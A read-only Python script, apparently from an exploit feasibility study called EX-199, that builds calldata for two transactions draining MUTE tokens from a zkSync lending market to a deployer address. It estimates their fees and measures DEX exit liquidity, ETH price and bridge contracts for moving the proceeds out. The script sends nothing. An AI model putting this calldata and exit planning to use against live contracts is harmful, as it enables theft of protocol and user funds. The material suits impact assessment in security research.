#!/usr/bin/env python3
"""Live exit-liquidity, gas/fee, bridge and price reads for EX-199 (read-only)."""
import json, os, time, requests
from eth_utils import keccak

RPC = os.environ.get("ZK_RPC", "https://mainnet.era.zksync.io")
OUT = os.path.dirname(os.path.abspath(__file__))
STATE = json.load(open(os.path.join(OUT, "live_state_pinned.json")))
PIN = STATE["pin"]["block"]
BH = hex(PIN)

def rpc(method, params, url=None):
    return requests.post(url or RPC, json={"jsonrpc": "2.0", "id": 1, "method": method, "params": params}, timeout=40).json()

def sel(sig): return "0x" + keccak(text=sig).hex()[:8]
def enc_addr(a): return "0"*24 + a[2:].lower()
def enc_u(x): return hex(int(x))[2:].rjust(64, "0")
def call(to, data, bh=BH): return rpc("eth_call", [{"to": to, "data": data}, bh])

MUTE = "0x0e97C7a0F8B2C9885C8ac9fC6136e829CbC21d42"
WETH = "0x5AEa5775959fBC2557Cc8789bC1bf90A239D9a91"
USDC = "0x3355df6D4C9C3035724fD0e3914dE96A5a83aaf4"
MUTE_MKT = "0xc97299abcbe1e40A75aCd42Bc4e80C0Cbcc95A23"
DEPLOYER = "0xa7b5583c01D3Fbe1B856C8fB07F9AbD36783D060"
AMT = 2526190003222138128024

raw = {"pin": PIN, "pinned_at_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}

# pools from live DexScreener query saved raw
ds_url = f"https://api.dexscreener.com/latest/dex/tokens/{MUTE}"
ds = requests.get(ds_url, timeout=30)
raw["dexscreener_http_status"] = ds.status_code
dsj = ds.json()
raw["dexscreener_raw"] = dsj
raw["pools_from_dexscreener"] = [
    {"pairAddress": p["pairAddress"], "dexId": p.get("dexId"), "base": p["baseToken"]["symbol"],
     "quote": p["quoteToken"]["symbol"], "priceUsd": p.get("priceUsd"),
     "liquidity_usd": p.get("liquidity", {}).get("usd")}
    for p in dsj.get("pairs", []) if p.get("chainId") == "zksync"
]

pools = ["0xb85feb6aF3412d690DFDA280b73EaED73a2315bC", "0x1bb4855770Eb93e96f5793ABCAcc3106c2Becf31"]
raw["pools"] = {}
for p in pools:
    d = {}
    for name, sig in [("token0", "token0()"), ("token1", "token1()"), ("getReserves", "getReserves()"),
                      ("pairFee", "pairFee()"), ("stable", "stable()"), ("totalSupply", "totalSupply()")]:
        d[name] = call(p, sel(sig))
    d["getAmountOut_sell_full_MUTE"] = call(p, sel("getAmountOut(uint256,address)") + enc_u(AMT) + enc_addr(MUTE))
    raw["pools"][p] = d

# token metadata
raw["tokens"] = {}
for n, a in [("MUTE", MUTE), ("WETH", WETH), ("USDC", USDC)]:
    raw["tokens"][n] = {"name": call(a, sel("name()")), "symbol": call(a, sel("symbol()")),
                        "decimals": call(a, sel("decimals()")), "totalSupply": call(a, sel("totalSupply()"))}

# ETH price live
cg = requests.get("https://api.coingecko.com/api/v3/simple/price?ids=ethereum&vs_currencies=usd", timeout=25)
raw["coingecko_eth_usd_status"] = cg.status_code
raw["coingecko_eth_usd_raw"] = cg.json()

# zks_estimateFee for both exploit transactions from deployer (owner already, so withdrawToken authorized)
payload = "0x" + enc_addr("0x000000000000000000000000000000000000bEEF")
callbytes = enc_u(32) + enc_u(32) + payload[2:]
become_cd = sel("_becomeImplementation(bytes)") + callbytes
withdraw_cd = sel("withdrawToken(address,address,uint256)") + enc_addr(MUTE) + enc_addr(DEPLOYER) + enc_u(AMT)
raw["tx_calldata"] = {"becomeImplementation": become_cd, "withdrawToken": withdraw_cd}
raw["zks_estimateFee_become"] = rpc("zks_estimateFee", [{"from": DEPLOYER, "to": MUTE_MKT, "data": become_cd, "value": "0x0"}])
raw["zks_estimateFee_withdraw"] = rpc("zks_estimateFee", [{"from": DEPLOYER, "to": MUTE_MKT, "data": withdraw_cd, "value": "0x0"}])

# bridges
raw["zks_getBridgeContracts"] = rpc("zks_getBridgeContracts", [])
raw["zks_getMainContract"] = rpc("zks_getMainContract", [])
raw["deployer_eth_balance"] = rpc("eth_getBalance", [DEPLOYER, BH])

# L1 contract check via RPC_URL env (key never logged)
eth_rpc = os.environ.get("RPC_URL")
raw["eth_l1"] = {}
if eth_rpc:
    l1 = rpc("eth_chainId", [], url=eth_rpc)
    raw["eth_l1"]["chainId"] = l1.get("result")
    blk = rpc("eth_getBlockByNumber", ["latest", False], url=eth_rpc)
    if "result" in blk:
        raw["eth_l1"]["block"] = int(blk["result"]["number"], 16)
        raw["eth_l1"]["baseFeePerGas"] = int(blk["result"]["baseFeePerGas"], 16) if blk["result"].get("baseFeePerGas") else None
        raw["eth_l1"]["timestamp"] = int(blk["result"]["timestamp"], 16)
    for name, addr in [("zksync_diamond_proxy", "0x32400084C286CF3E17e7B677ea9583e60a000324"),
                       ("l1SharedDefaultBridge", "0x8829ad80e425c646dab305381ff105169feece56"),
                       ("l1Erc20DefaultBridge", "0x57891966931eb4bb6fb81430e6ce0a03aabde063")]:
        code = rpc("eth_getCode", [addr, "latest"], url=eth_rpc)
        raw["eth_l1"][name] = {"address": addr, "code_size": (len(code.get("result", "0x"))-2)//2}

# sanity check output
def u(r): return int(r["result"], 16) if "result" in r else None
calc = {
    "mute_raw_balance": u(STATE["markets_raw"][MUTE_MKT.lower()]["underlying_balance_market"]),
    "pin": PIN,
    "zks_fee_become": raw["zks_estimateFee_become"],
    "zks_fee_withdraw": raw["zks_estimateFee_withdraw"],
    "pool_prices": raw["pools"],
}
with open(os.path.join(OUT, "economics_raw.json"), "w") as f:
    json.dump(raw, f, indent=2)
print(json.dumps({"pools": {k: {"reserves": v["getReserves"].get("result"), "fee": v["pairFee"].get("result"), "stable": v["stable"].get("result"), "out": v["getAmountOut_sell_full_MUTE"].get("result"), "err": v["getAmountOut_sell_full_MUTE"].get("error")} for k, v in raw["pools"].items()},
                  "eth_price": raw["coingecko_eth_usd_raw"],
                  "est_become": raw["zks_estimateFee_become"],
                  "est_withdraw": raw["zks_estimateFee_withdraw"],
                  "bridges": raw["zks_getBridgeContracts"],
                  "eth_l1": raw.get("eth_l1")}, indent=2))
